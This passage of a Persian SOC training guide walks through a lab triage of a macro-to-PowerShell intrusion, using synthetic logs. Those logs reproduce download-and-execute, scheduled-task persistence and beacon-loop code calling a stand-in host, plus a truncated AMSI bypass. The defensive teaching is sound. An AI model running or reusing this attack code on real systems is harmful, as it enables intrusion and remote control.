Event ID 4104   Level: Verbose   TimeCreated: 2026-12-18T07:52:31.688Z   Computer: WS01.corp.internal
UserID: S-1-5-21-1587564213-3092312768-3042459991-1142
Creating Scriptblock text (1 of 1):
$n='OneDrive Sync Health-S-1-5-21-1587564213-3092312768-3042459991-1142';$a=New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...';$g=New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(30) -RepetitionInterval (New-TimeSpan -Minutes 30);Register-ScheduledTask -TaskName $n -Action $a -Trigger $g -Force|Out-Null;IEX (New-Object Net.WebClient).DownloadString('http://update.payroll-notice.example/p/upd.ps1')

ScriptBlock ID: e3a91c52-7f04-4d6b-9a8e-5c2b1f0d7a63
Path:
```

خط به خط :
- ‏`$n='OneDrive Sync Health-S-1-5-21-...-1142'` : نام task شبیه task‌های واقعی OneDrive است که SID کاربر را در نام دارند. masquerading (T1036.004).
- ‏`New-ScheduledTaskAction` : task یک PowerShell مخفی با یک command رمزشده‌ی دیگر اجرا می‌کند. ‏`SQBFAFgA` یعنی `IEX` (بخش 2.5).
- ‏`New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(30) -RepetitionInterval (New-TimeSpan -Minutes 30)` : اولین اجرا 30 دقیقه بعد، و بعد هر 30 دقیقه.
- ‏`Register-ScheduledTask ... -Force` : task در سطح کاربر ساخته می‌شود. admin لازم ندارد.
- ‏`IEX (New-Object Net.WebClient).DownloadString(...)` : اسکریپت دوم را از اینترنت می‌گیرد و در حافظه اجرا می‌کند. هیچ فایلی روی دیسک نمی‌ماند.

‏rule ‏101730 روی همین 4104 fire کرده، چون `DownloadString` و `IEX` در یک block هستند.

اگر 4104 نبود، همان command line را روی SRV-LNX01 decode کن :

```bash
python3 -I L1-07-decode-ps.py --cmdline 'powershell.exe -nop -w hidden -enc <base64 کامل از event>'
```

اسکریپت لایه‌ی دوم (`-enc` داخل argument ‏task) را هم خودکار باز می‌کند :

```text
--- layer 2: nested -EncodedCommand (utf-16-le) ---
IEX (New-Object Net.WebClient).DownloadString('http://update.payroll-notice.example/p/upd.ps1')
--- IOCs (defanged) ---
  url    hxxp://update[.]payroll-notice[.]example/p/upd[.]ps1
--- keyword hits ---
  download, execute, persistence, hidden_window
```

#### گام 4 (08:01) : persistence و ساعت

‏query :

```text
agent.name:WS01 and (rule.id:101726 or rule.id:101733 or data.win.system.eventID:106)
```

‏4698 (ساختگی، خلاصه) :

```text
Event ID 4698   A scheduled task was created.   TimeCreated: 2026-12-18T07:52:32.090Z   Computer: WS01.corp.internal
Subject:
   Security ID:    S-1-5-21-1587564213-3092312768-3042459991-1142
   Account Name:   m.ahmadi
   Account Domain: CORP
   Logon ID:       0x5B3A1C
Task Information:
   Task Name:      \OneDrive Sync Health-S-1-5-21-1587564213-3092312768-3042459991-1142
   Task Content:   ... <Triggers><TimeTrigger><Repetition><Interval>PT30M</Interval></Repetition>
                   <StartBoundary>2026-12-18T08:22:32</StartBoundary><Enabled>true</Enabled></TimeTrigger></Triggers>
                   ... <Actions Context="Author"><Exec><Command>powershell.exe</Command>
                   <Arguments>-nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA...</Arguments></Exec></Actions>
Other Information:
   ClientProcessId: 7716
   ParentProcessId: 6248
```

- ‏`Logon ID` همان `0x5B3A1C` ِ Sysmon 1 است. task در همان session کاربر ساخته شده.
- ‏`ClientProcessId: 7716` همان PowerShell است و `ParentProcessId: 6248` همان Word. این field‌ها از Windows 10 1903 مستند شده‌اند. اگر در محیط مشتری (build قدیمی) نیست، همبستگی را با زمان (07:52:32، یک ثانیه بعد از PowerShell) و `Logon ID` بساز، و با 4103.
- ‏`StartBoundary` : ‏**08:22:32**. ساعت ویندوزهای lab ‏UTC است. یعنی اولین اجرای persistence ساعت 08:22:32 UTC است.
- ساعت الان 08:01 است. 21 دقیقه وقت هست.

یک تصمیم senior همین‌جاست : لازم نیست verdict کامل شود تا به Tier 2 خبر بدهی.
ساعت 08:02 یک پیام کوتاه به on-call ‏Tier 2 :

```text
T-1070 heads-up: WS01 (m.ahmadi) Word macro -> encoded PowerShell -> scheduled task
"\OneDrive Sync Health-S-1-5-21-...-1142" first run 08:22:32 UTC, every 30 min, downloads and runs a remote script.
Full triage in progress, verdict by 08:10.
```

#### گام 5 (08:03) : شبکه

‏Sysmon 22 و 3 (ساختگی) :

```text
Event ID 22 (DNSEvent)   UtcTime: 2026-12-18 07:52:32.640   ProcessId: 7716
QueryName:    update.payroll-notice.example
QueryStatus:  0
QueryResults: ::ffff:198.51.100.23;
Image:        C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe

Event ID 3 (NetworkConnect)   UtcTime: 2026-12-18 07:52:32.671   ProcessId: 7716
Protocol: tcp   Initiated: true
SourceIp: 10.10.10.21   SourcePort: 50644
DestinationIp: 198.51.100.23   DestinationPort: 80
```

‏Security Onion، Hunt، بازه‌ی 07:50 تا 08:05 :

```text
source.ip:10.10.10.21 AND destination.ip:198.51.100.23
```

‏Zeek ‏http.log (ساختگی، field‌های مهم) :

```text
ts              2026-12-18T07:52:32.702Z
id.orig_h:p     10.10.10.21:50644
id.resp_h:p     198.51.100.23:80
method          GET
host            update.payroll-notice.example
uri             /p/upd.ps1
user_agent      (empty)
status_code     200
resp_body_len   4312
resp_mime_types text/plain
```

- ‏`SourcePort` ‏50644 در Sysmon 3 و Zeek یکی است. host و شبکه به هم قفل شدند (BASE-05).
- ‏`status_code 200` و `resp_body_len 4312` : دانلود موفق بود. یعنی اسکریپت دوم به WS01 رسید.
- ‏`user_agent` خالی : `Net.WebClient` به‌صورت پیش‌فرض header ‏User-Agent نمی‌فرستد. ‏`Invoke-WebRequest` یک UA با `WindowsPowerShell/5.1` می‌فرستد. درخواست HTTP بدون UA به یک فایل `.ps1` یک ایده‌ی hunt است (بخش 10).
- ‏Suricata برای این جریان alert نداده. ‏detection این حادثه سمت host بود، نه شبکه.

#### گام 6 (08:05) : اسکریپت دوم و Defender

‏4104 دوم (ساختگی؛ خط اول عمداً ناقص) :

```text
Event ID 4104   Level: Warning   TimeCreated: 2026-12-18T07:52:33.105Z   Computer: WS01.corp.internal
Creating Scriptblock text (1 of 1):
[Ref].Assembly.GetType('System.Management.Automation.'+'Am'+'siUtils') <... بقیه‌ی خط در این کتاب حذف شده ...>
$h='update.payroll-notice.example'
$id=[Environment]::MachineName+'_'+[Environment]::UserName
while($true){
  try{ $r=(New-Object Net.WebClient).DownloadString("http://$h/p/c?i=$id"); if($r){ IEX $r } }catch{}
  Start-Sleep -Seconds 300
}

ScriptBlock ID: 9b4f27d0-6c3e-4a18-b2d5-71e0c4a9f386
Path:
```

آنچه حذف شد : ادامه‌ی خط اول، که تلاش برای خاموش کردن AMSI است. برای تشخیص، همان تکه‌ی اول کافی است و کد کاری لازم نیست.

- ‏`Level: Warning` : خود PowerShell این block را مشکوک دیده (بخش 2.5).
- خط اول : تلاش برای AMSI bypass با reflection (T1685). ‏`'Am'+'siUtils'` همان ترفند تکه‌تکه کردن رشته است. ‏rule ‏101731 روی `[ref].assembly.gettype` و `'am'+'si` fire کرده.
- بقیه : یک حلقه‌ی beacon هر 300 ثانیه که دستور بعدی را از سرور می‌گیرد و اجرا می‌کند (T1071.001، T1105).
- این‌که 4104 برای block ای که AMSI متوقف کرده هم نوشته می‌شود را با منبع رسمی تأیید نکرده‌ام. در این نمونه فرض کرده‌ام نوشته شده (بخش 10.4).

‏Defender 1116 (ساختگی؛ نام تهدید ساختگی است) :

```text
Event ID 1116   Level: Warning   TimeCreated: 2026-12-18T07:52:33.218Z   Computer: WS01.corp.internal
 Name:              Trojan:PowerShell/L107Constructed.A
 Severity:          Severe
 Detection Source:  AMSI
 User:              CORP\m.ahmadi
 Process Name:      C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
```

و Sysmon 5 :

```text
Event ID 5 (ProcessTerminated)   UtcTime: 2026-12-18 07:52:33.611   ProcessId: 7716
Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
```

‏query برای این‌که beacon اجرا نشده :

```text
agent.name:WS01 and data.win.system.eventID:3 and data.win.eventdata.destinationIp:"198.51.100.23"
```

نتیجه : فقط همان یک اتصال 07:52:32. بعد از 07:52:33 هیچ.

جمع‌بندی «چه موفق شد، چه block شد» :

| مرحله | زمان | نتیجه | evidence |
|---|---|---|---|
| ‏macro ‏→ PowerShell | 07:52:31 | موفق | ‏Sysmon 1، 101701 |
| ساخت task | 07:52:32 | **موفق** | ‏4698، 106، 4103 |
| دانلود اسکریپت دوم | 07:52:32 | **موفق** | ‏Sysmon 3، Zeek ‏200 |
| اجرای اسکریپت دوم (AMSI bypass و beacon) | 07:52:33 | ‏block شد | ‏1116 ‏AMSI، Sysmon 5، نبود اتصال بعدی |
| اجرای task | 08:22:32 | هنوز رخ نداده | ‏StartBoundary در 4698 |

‏«Defender block کرد» فقط ردیف چهارم است.
ردیف دوم یعنی هر 30 دقیقه همین زنجیره دوباره اجرا می‌شود. اگر روزی امضای Defender آن را نشناسد، یا مهاجم اسکریپت سرور را عوض کند، بار بعد موفق می‌شود.

#### گام 7 (08:06) : منشأ و scope

منشأ archive :

```text
agent.name:WS01 and data.win.system.eventID:11 and data.win.eventdata.targetFilename:*Payroll_Adjustment_Dec2026*
```

```text
Event ID 11   UtcTime: 2026-12-18 07:51:02.377   Image: C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE
TargetFilename: C:\Users\m.ahmadi\Downloads\Payroll_Adjustment_Dec2026.zip

Event ID 11   UtcTime: 2026-12-18 07:52:04.912   Image: C:\Program Files\7-Zip\7zFM.exe
TargetFilename: C:\Users\m.ahmadi\AppData\Local\Temp\7zO4A1C2E5B\Payroll_Adjustment_Dec2026.docm
```

- ‏zip از Outlook ذخیره شده. پس از email آمده.
- ‏docm را 7-Zip در Temp استخراج کرده. اگر این نسخه‌ی 7-Zip ‏MotW را منتقل نکند، Word آن را «از اینترنت» نمی‌بیند و block ‏macro اینترنتی اعمال نمی‌شود. کاربر فقط نوار زرد را می‌بیند. این را در گام بعد Tier 2 با `Get-Item -Stream *` روی فایل تأیید می‌کند. ‏7-Zip از نسخه‌ی 22.00 می‌تواند MotW را منتقل کند، ولی به‌صورت پیش‌فرض خاموش است : در GUI گزینه‌ی «Propagate Zone.Id stream» در Tools، Options، و در خط فرمان سوئیچ `-snz` (SANS ISC). پس یک 7-Zip نصب پیش‌فرض همین شکاف را دارد.
- ‏Wildcard ابتدای مقدار در query روی field ‏keyword کند است. در lab مشکلی نیست؛ در indexer بزرگ بازه را کوچک کن.

‏email در EX01، با اسکریپت L1-04 (کار Tier 1 در این SOC؛ فقط خواندن) :

```powershell
# EX01، Exchange Management Shell
.\L1-04-Get-PhishingScope.ps1 -Sender 'payroll@payroll-notice.example' -Subject 'December payroll adjustment' `
  -Start (Get-Date '2026-12-18T07:00:00Z') -End (Get-Date '2026-12-18T08:10:00Z')
```

- ‏`-Sender` در حالت جست‌وجو با query اجباری است و `-Subject` اختیاری. وقتی Message-ID را داشتی، `-MessageId` دقیق‌تر است (L1-04 بخش 3.8).
- خروجی زیر خلاصه‌ی ساختگی است. بخش «message» را از header همان email اضافه کرده‌ام؛ اسکریپت L1-04 فقط بخش recipient‌ها را چاپ می‌کند.

```text
==== message (from the mail header) ====
From       : payroll@payroll-notice.example   (sending IP 203.0.113.77)
Subject    : December payroll adjustment - please review
Message-ID : <5e0d7a13c9b24f6e@payroll-notice.example>
Attachment : Payroll_Adjustment_Dec2026.zip
==== recipient outcomes ====
  m.ahmadi@corp.internal     RECEIVE -> DELIVER   07:48:31
  s.rahimi@corp.internal     RECEIVE -> DELIVER   07:48:31
  f.sultani@corp.internal    RECEIVE -> DELIVER   07:48:31
Recipients with DELIVER : 3
```

بررسی دو گیرنده‌ی دیگر :

```text
(agent.name:WS02) and (data.win.eventdata.image:*7zFM.exe or data.win.eventdata.targetFilename:*Payroll_Adjustment_Dec2026* or rule.id:(101700 or 101701))
```

- ‏WS02 ‏(s.rahimi) : هیچ نتیجه‌ای از 07:48 تا 08:07. ‏email رسیده ولی باز نشده، یا باز شده و attachment ذخیره نشده. در ticket : «no execution seen on WS02 as of 08:07».
- ‏f.sultani : mailbox در EX01 هست ولی host او در lab نیست. در ticket : «not checked, no endpoint telemetry».
- همان hash و دامنه روی همه‌ی host‌ها در 7 روز گذشته :

```text
data.win.eventdata.queryName:"update.payroll-notice.example" or data.win.eventdata.destinationIp:"198.51.100.23"
```

نتیجه : فقط WS01، فقط 07:52:32.

#### گام 8 (08:09) : verdict و escalation

‏verdict ‏True Positive، ساعت 08:09:20.
دلیل در یک خط : macro در یک سند email‌شده PowerShell رمزشده اجرا کرد، یک scheduled task ماندگار ساخت و اسکریپت دوم را از اینترنت دانلود کرد؛ فقط اجرای اسکریپت دوم با AMSI block شد.

‏severity : ‏P2. دلیل : نفوذ تأییدشده روی یک کلاینت عادی با کاربر غیر privileged (L1-01 بخش ماتریس، ردیف «بدافزار اجراشده روی یک کلاینت»). نشانه‌ای از حساب privileged، DC یا چند host نیست. اگر task اجرا شود و beacon برقرار شود، Tier 2 می‌تواند به P1 ببرد.

‏escalation ساعت 08:10 به Tier 2 با تلفن، چون persistence در کمتر از 15 دقیقه اجرا می‌شود. ‏P2 در L1-01 فقط پیام و ticket می‌خواهد؛ این‌جا زمان اجرای task دلیل تماس است.

‏containment پیشنهادی Tier 1 (اجرا با Tier 2 و طبق runbook) :
1. غیرفعال کردن task قبل از 08:22:32. **حذف نکن** : XML آن evidence است.
2. ‏block ‏`update.payroll-notice.example` و `198.51.100.23` در FW01 و DNS ‏DC01.
3. ‏isolate کردن WS01 با firewall خود host، با نگه داشتن ارتباط به Wazuh ‏(10.10.10.50:1514). در lab با `L1-07-Set-HostIsolation.ps1 -Enable` (افزوده‌ی بخش 10.2). خاموش نکن : حافظه evidence است (L2-03).
4. ‏purge ‏email از سه mailbox با روش L1-04 بخش 3.9، بعد از ذخیره‌ی شاهد.
5. ‏reset ‏password ‏m.ahmadi پیشنهاد نمی‌شود مگر Tier 2 نشانه‌ای از دسترسی به credential پیدا کند. هیچ نشانه‌ای در این triage نیست.

یادداشت Tier 2 در ticket (ساختگی، برای کامل بودن پرونده) :

```text
08:14 b.tehrani  task "\OneDrive Sync Health-S-1-5-21-...-1142" DISABLED on WS01 (schtasks /change /s WS01 /tn ... /disable), XML exported to case folder
08:16 b.tehrani  FW01 alias BLOCK_T1070: 198.51.100.23; DC01 DNS zone payroll-notice.example -> 0.0.0.0
08:19 b.tehrani  WS01 host firewall isolation, allow only 10.10.10.50:1514/tcp and DC01; agent 002 still Active
08:25 b.tehrani  verified: no TaskScheduler 200/201 and no powershell with parent svchost -s Schedule after 08:22:32
08:30 b.tehrani  memory capture planned (L2-03); docm requested from EX01 for static analysis (olevba, L1-04)
```

### 4.4 ticket کامل

```text
Ticket ID        : T-1070
Title            : Word macro -> encoded PowerShell, scheduled task persistence on WS01 - m.ahmadi
Severity         : P2 -> P2 (confirmed execution and persistence on a standard client; no privileged account, single host)
Status           : Escalated
Analyst / shift  : L1 analyst / morning
Alert time (UTC) : 2026-12-18 07:52:31
Ack time (UTC)   : 2026-12-18 07:55:40
Verdict time(UTC): 2026-12-18 08:09:20

1. SUMMARY
   m.ahmadi on WS01 opened Payroll_Adjustment_Dec2026.docm (from a mailed ZIP, opened in 7-Zip) at 07:52:05 and enabled
   macros; Word started hidden encoded PowerShell (07:52:31) that registered a user scheduled task (first run 08:22:32,
   every 30 min) and downloaded a second-stage script from update.payroll-notice.example (HTTP 200). Defender AMSI
   blocked the second stage at 07:52:33. Persistence was active until disabled by Tier 2 at 08:14.

2. ALERT
   Rule ID / name / level : 101701 / Office spawned PowerShell with encoded or hidden command / 14
   Log source             : Sysmon 1, WS01 (agent 002)
   Why it fired           : ParentImage ...\WINWORD.EXE, Image powershell.exe, CommandLine has -w hidden and -enc

3. CONTEXT
   Host   : WS01 10.10.10.21, standard client, owner m.ahmadi, LAN
   User   : CORP\m.ahmadi, standard user, Medium integrity
   Source / destination : update.payroll-notice.example 198.51.100.23:80 (external, no business relation)
   Approved change or test in this window : no (no change ticket; last L1-07 lab test was 2026-12-17)

4. EVIDENCE
   - 07:48:31 EX01 message tracking: DELIVER to m.ahmadi, s.rahimi, f.sultani; Message-ID <5e0d7a13c9b24f6e@payroll-notice.example>
   - 07:51:02 Sysmon 11 OUTLOOK.EXE wrote ...\Downloads\Payroll_Adjustment_Dec2026.zip
   - 07:52:04 Sysmon 11 7zFM.exe wrote ...\Temp\7zO4A1C2E5B\Payroll_Adjustment_Dec2026.docm
   - 07:52:05 Sysmon 1 WINWORD.EXE PID 6248 opened that .docm (parent 7zFM.exe PID 3360)
   - 07:52:31 Sysmon 1 powershell.exe PID 7716 -nop -w hidden -enc ..., parent WINWORD.EXE 6248 (rule 101701)
   - 07:52:31 4104 ScriptBlockId e3a91c52-...: Register-ScheduledTask + IEX DownloadString (rule 101730)
   - 07:52:32 4698 + TaskScheduler 106: "\OneDrive Sync Health-S-1-5-21-...-1142", hidden -enc PowerShell, StartBoundary 08:22:32, PT30M (rule 101726)
   - 07:52:32 Sysmon 22/3 PID 7716 -> update.payroll-notice.example 198.51.100.23:80, src port 50644
   - 07:52:32 Zeek http.log GET /p/upd.ps1 200, 4312 bytes, no User-Agent
   - 07:52:33 4104 ScriptBlockId 9b4f27d0-...: AMSI tampering attempt + 300 s beacon loop (rule 101731)
   - 07:52:33 Defender 1116 Detection Source AMSI, process powershell.exe (rule 101740); 07:52:33 Sysmon 5 PID 7716 ended
   - after 07:52:33 no further connection from WS01 to 198.51.100.23 (Sysmon 3, Zeek)
   Queries used :
   - agent.name:WS01 and data.win.system.eventID:1 and data.win.eventdata.user:"CORP\\m.ahmadi"
   - agent.name:WS01 and data.win.system.eventID:4104 (07:52:30-07:52:35)
   - agent.name:WS01 and (rule.id:101726 or rule.id:101733 or data.win.system.eventID:106)
   - SO Hunt: source.ip:10.10.10.21 AND destination.ip:198.51.100.23
   - data.win.eventdata.queryName:"update.payroll-notice.example" or data.win.eventdata.destinationIp:"198.51.100.23" (all agents, 7 days)

5. ANALYSIS
   Did the activity really happen : yes (Sysmon 1, 4104, 4698, network)
   Did it succeed                 : partly - persistence created and stage 2 downloaded; stage 2 execution blocked by AMSI
   Scope (other hosts / users)    : 3 recipients; WS02 no execution seen as of 08:07; f.sultani no endpoint telemetry
   ATT&CK (v20.1)                 : T1566.001, T1553.005, T1204.002, T1059.005 (inferred), T1059.001, T1027.010,
                                    T1053.005, T1036.004, T1105, T1071.001, T1685 (attempt)

6. VERDICT
   True Positive
   Reason in one line : macro-driven PowerShell created persistence and fetched a second stage; only stage 2 execution was blocked.

7. ACTIONS
   Taken (who, when UTC)  : 08:02 heads-up to Tier 2 on-call; 08:10 phone escalation
   Recommended            : disable (not delete) the task before 08:22:32; block domain/IP at FW01 and DNS; host-firewall
                            isolation keeping agent 002; no shutdown (memory); purge mail from 3 mailboxes after evidence copy;
                            static analysis of the .docm (L1-04); check MotW propagation of the 7-Zip version
   Escalated to / at      : Tier 2 on-call, 2026-12-18 08:10
   Tuning / root-cause request : root cause - archive tool without MotW propagation lets internet macros run;
                            request: enforce ASR d4f940ab (Office child processes) in Block after audit review;
                            request: 7-Zip setting "Propagate Zone.Id stream" or replace with built-in extraction

8. NOT CHECKED / OPEN QUESTIONS
   - macro source itself (no VBA telemetry); needs the .docm
   - MotW on the extracted .docm (needs live access)
   - f.sultani endpoint
   - whether 4104 captured the full stage 2 (only one part seen, MessageTotal 1)

9. IOCs
   - sender payroll@payroll-notice[.]example, 203.0.113[.]77, Message-ID <5e0d7a13c9b24f6e@payroll-notice[.]example>
   - hxxp://update[.]payroll-notice[.]example/p/upd[.]ps1, 198.51.100[.]23
   - task name "OneDrive Sync Health-<user SID>"
   - Payroll_Adjustment_Dec2026.zip SHA256 8c2e1f7a4b9d3e06c5a1f8b2d7e4c9a03b6f1e8d2c7a5b9e4f0d3c6a8b1e7f2d
   - Payroll_Adjustment_Dec2026.docm SHA256 4f9a2c7e1b8d3f6a0c5e9b2d7f4a1c8e3b6d0f9a2e5c8b1d4f7a0e3c6b9d2f5a
```

‏hash‌ها ساختگی‌اند.

### 4.5 راستی‌آزمایی

- ‏ack تا verdict : 07:55:40 تا 08:09:20، یعنی 13 دقیقه و 40 ثانیه. زیر سقف 15 دقیقه.
- هر خط evidence یک زمان UTC و یک منبع دارد و query آن در ticket هست.
- زنجیره‌ی زمانی سازگار است : 07:48:31 ‏email، 07:51:02 ‏zip، 07:52:04 ‏docm، 07:52:05 Word، 07:52:31 PowerShell، 07:52:32 task و دانلود، 07:52:33 ‏block.
- ‏PID‌ها و `Logon ID` در Sysmon 1، 4698 و 4103 یکی‌اند : 7716، 6248، `0x5B3A1C`.
- ‏SourcePort ‏50644 در Sysmon 3 و Zeek یکی است.
- بعد از 08:22:32 هیچ TaskScheduler 200 و هیچ PowerShell با parent ‏`svchost.exe -s Schedule` روی WS01 نیست. یعنی containment به‌موقع بود.

### 4.6 زنجیره‌ی حمله در یک نگاه

```mermaid
flowchart TB
  M["07:48 email با zip<br/>T1566.001"] --> Z["07:51 Outlook ذخیره، 7-Zip استخراج بدون MotW<br/>T1553.005"]
  Z --> W["07:52:05 Word، Enable Content<br/>T1204.002، T1059.005"]
  W --> P["07:52:31 powershell -w hidden -enc<br/>T1059.001، T1027.010"]
  P --> T["07:52:32 task OneDrive Sync Health<br/>T1053.005، T1036.004"]
  P --> D["07:52:32 دانلود upd.ps1<br/>T1105"]
  D --> A["07:52:33 AMSI bypass و beacon<br/>T1685، T1071.001"]
  A -->|"AMSI block"| X["Defender 1116"]
  T -->|"08:22:32 اجرای بعدی"| R["قبل از اجرا غیرفعال شد : 08:14"]
```

### 4.7 خلاصه‌ی روش

1. ‏event خام، نه عنوان alert.
2. ‏parent و ancestor تا منشأ فایل.
3. متن واقعی از 4104؛ decode فقط اگر 4104 نیست.
4. هر مرحله را جدا ارزیابی کن : موفق یا block.
5. ‏persistence و ساعت اجرای بعدی. اگر نزدیک است، اول خبر بده.
6. شبکه را از دو طرف تأیید کن : Sysmon 3 و Zeek با همان پورت.
7. ‏scope از منشأ (email) به همه‌ی گیرنده‌ها.
8. ‏verdict، severity، escalation، containment پیشنهادی با «حذف نکن، خاموش نکن».

## 5. اشتباه‌های رایج و نکته‌های میدانی

- ‏alert روی نام binary : `rundll32.exe` یا `certutil.exe` به‌تنهایی صف را پر می‌کند. شرط باید روی آرگومان، مسیر یا رابطه باشد.
- فقط `Image` : یک LOLBin با نام دیگر از rule رد می‌شود. ‏`OriginalFileName` را کنارش بگذار. برعکس هم هست : نام Office در مسیر غیر Office یعنی masquerade (مسیر A بخش 3.4).
- ‏decode در سایت آنلاین : داده‌ی مشتری را بیرون می‌برد و گاهی نتیجه‌ی اشتباه می‌دهد (UTF-8 به‌جای UTF-16LE). 4104 یا decoder محلی.
- ‏«Defender block کرد، بستم» : block فقط یک مرحله است. مرحله‌های قبل از آن ممکن است موفق شده باشند (بخش 4، جدول گام 6).
- حذف task یا فایل در containment : XML ‏task، فایل docm و Run key همه evidence‌اند. اول export، بعد disable، حذف با Tier 2 و بعد از تحلیل.
- خاموش کردن host : حافظه، process‌های زنده و اتصال‌ها از بین می‌روند. isolate کن، خاموش نکن (L2-03).
- ‏persistence task فقط با `schtasks.exe` : ‏`Register-ScheduledTask` و COM هیچ process ای نمی‌سازند. منبع درست 4698 است.
- ‏PowerShell 7 فراموش‌شده : policy و channel جدا. اگر `pwsh.exe` روی host هست و `PowerShellCore/Operational` جمع نمی‌شود، یک نقطه‌ی کور داری.
- ‏4104 ناقص : اسکریپت بزرگ چند تکه است. ‏`MessageNumber` و `MessageTotal` را ببین و تکه‌ها را با `ScriptBlockId` بچسبان. اگر تکه‌ای نیست، log پر شده یا event drop شده.
- ‏event‌های level 0 در Wazuh : Sysmon 1، 4103 و 4104 عادی در `wazuh-alerts-*` نیستند. برای pivot در triage یا archive (`wazuh-archives-*`، با هزینه‌ی دیسک) لازم داری، یا rule دیداری LAB ONLY مثل BASE-01، یا EDR. این را قبل از قرارداد با مشتری روشن کن.
- حروف بزرگ و کوچک در query : field‌های keyword در indexer به حروف حساس‌اند. Office خودش را `WINWORD.EXE` می‌نویسد. ‏`data.win.eventdata.parentImage:*winword.exe` ممکن است هیچ چیزی پیدا نکند. هر دو شکل را بنویس یا از rule (که `(?i)` دارد) شروع کن.
- همه‌ی شکل‌های `-EncodedCommand` : `-e`، `-ec`، `-en`، `-enc`، `/enc` و حتی en dash به‌جای خط تیره را PowerShell می‌پذیرد. rule ای که فقط `-enc` را می‌گیرد، دور زده می‌شود.
- اندازه‌ی `PowerShell/Operational` : با module logging در چند روز پر می‌شود. وقتی حادثه‌ی 10 روز پیش را بررسی می‌کنی، 4104 آن روز دیگر روی host نیست. اندازه را بزرگ کن و به SIEM بفرست.
- ‏transcript محلی : مهاجمی که روی host است آن را می‌خواند و پاک می‌کند. برای مشتری، share فقط-نوشتنی (بخش 10).
- ‏allowlist با نام task : ‏`OneDrive ... -S-1-5-21-...` شبیه task واقعی است. هرگز با نام task استثنا نساز؛ با action و امضای binary.
- ‏MpTest در صف : تست AMSI را از صف triage جدا کن (rule ‏101741) ولی در health check نگه دار.
- ‏ASR مستقیم در Block : یک macro اداری مالی که Excel از آن `cmd.exe` می‌سازد، صبح اول ماه از کار می‌افتد. اول Audit و جمع کردن 1122.
- ‏`Image` در Sysmon 13 : برای service، `services.exe` است و برای task، `svchost.exe`. دنبال `sc.exe` یا PowerShell در Sysmon 13 نگرد؛ آن را در Sysmon 1 و 4103 ببین.
- ‏parent ‏Run key : در logon، `explorer.exe` همه‌ی Run key‌ها را اجرا می‌کند. «parent ‏explorer، پس کاربر خودش اجرا کرده» برای چیزی که چند ثانیه بعد از logon اجرا شده، نتیجه‌ی اشتباه است.
- ‏UtcTime و TimeCreated : ‏Sysmon زمان را در `UtcTime` به UTC می‌نویسد. `TimeCreated` در Event Viewer به وقت محلی نمایش داده می‌شود. در lab هر دو UTC‌اند؛ نزد مشتری تهرانی، 3:30 فاصله دارند.
- ‏live response بدون مجوز : اجرای اسکریپت روی host مشتری، حتی فقط-خواندنی، باید در runbook یا ticket مجوز داشته باشد. خروجی‌ها داده‌ی محرمانه‌ی مشتری‌اند.

## 6. بینش‌های senior در برابر junior

### 6.1 «Defender block کرد»

موقعیت : یک alert ‏AMSI یا 1116 با وضعیت blocked، کنار یک alert ‏Office ‏→ PowerShell.
‏junior : می‌بیند action موفق بوده و ticket را با «remediated by AV» می‌بندد.
‏senior : زنجیره را مرحله به مرحله جدا می‌کند و برای هر مرحله می‌پرسد «موفق یا block». می‌داند AMSI فقط همان script block را دیده و هر چه قبل از آن اجرا شده، اجرا شده. دنبال persistence و دانلود قبلی می‌گردد.
درس : ‏block یعنی یک مرحله متوقف شد، نه این‌که حمله شکست خورد.

### 6.2 decode در جای اشتباه

موقعیت : یک command ‏`-enc` طولانی در alert.
‏junior : base64 را در یک سایت decode آنلاین paste می‌کند، یا با UTF-8 decode می‌کند و متن پر از نقطه می‌بیند و گیج می‌شود.
‏senior : اول 4104 همان PID و همان ثانیه را باز می‌کند، چون متن واقعی و لایه‌های داخلی آن‌جاست. اگر 4104 نیست، با یک decoder محلی و UTF-16LE. هیچ داده‌ی مشتری را بیرون نمی‌برد.
درس : ‏4104 جواب است؛ decode فقط برای وقتی که 4104 نداری.

### 6.3 task ای که schtasks نداشت

موقعیت : یک rule ‏«persistence با scheduled task» که روی `schtasks.exe /create` در Sysmon 1 نوشته شده، ماه‌ها هیچ alert ای نداده.
‏junior : نتیجه می‌گیرد هیچ task مخربی ساخته نشده.
‏senior : می‌داند `Register-ScheduledTask`، COM از macro و WMI هیچ `schtasks.exe` ای نمی‌سازند. rule را به 4698 منتقل می‌کند و با شبیه‌سازی `ScheduledTaskCim` ثابت می‌کند که rule قبلی کور بود.
درس : ‏detection را روی اثر (task ساخته شد) بنویس، نه روی ابزار (schtasks).

### 6.4 استثنایی که در باز گذاشت

موقعیت : یک add-in مالی در Excel ‏`cmd.exe` می‌سازد و alert ‏Office child هر روز صف را پر می‌کند.
‏junior : یک استثنا می‌گذارد : «اگر parent ‏EXCEL.EXE و child ‏cmd.exe است، level 0». صف خلوت می‌شود.
‏senior : استثنا را دقیق می‌نویسد : همان `ParentCommandLine` (فایل مشخص در مسیر مشخص)، همان `CommandLine` ِ child، و تاریخ بازبینی. می‌داند استثنای عمومی دقیقاً همان مسیری است که مهاجم بعدی با یک فایل Excel از آن رد می‌شود.
درس : استثنا باید باریک‌تر از حمله باشد، نه پهن‌تر از کار عادی.

### 6.5 containment ای که evidence را پاک کرد

موقعیت : task مخرب پیدا شده و اضطراب بالاست.
‏junior : task را با `Unregister-ScheduledTask` حذف می‌کند، فایل docm را پاک می‌کند و host را restart می‌کند.
‏senior : task را export و disable می‌کند، فایل را hash و کپی می‌کند، host را با firewall ایزوله می‌کند و روشن نگه می‌دارد. حذف را بعد از جمع‌آوری evidence و با تأیید Tier 2 انجام می‌دهد.
درس : ‏containment یعنی متوقف کردن، نه پاک کردن.

### 6.6 ساعت persistence

موقعیت : در وسط triage، 4698 نشان می‌دهد task ‏20 دقیقه‌ی دیگر اجرا می‌شود.
‏junior : triage را با حوصله تمام می‌کند و در پایان escalate می‌کند. task قبل از escalation اجرا می‌شود.
‏senior : همان لحظه یک heads-up کوتاه به Tier 2 می‌فرستد و بعد triage را ادامه می‌دهد. زمان اجرای بعدی را در ticket می‌نویسد.
